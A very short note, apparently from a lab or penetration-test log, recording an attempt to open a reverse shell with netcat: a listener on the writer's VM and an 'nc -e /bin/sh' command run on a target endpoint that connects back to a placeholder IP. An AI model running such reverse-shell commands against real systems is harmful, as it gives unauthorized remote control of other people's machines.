Attempted a shell using netcat.

Ran the following on my VM

`nc -lvp 1234`

Ran the following on our endpoint

`nc -e /bin/sh INSERT_IP_HERE 1234`

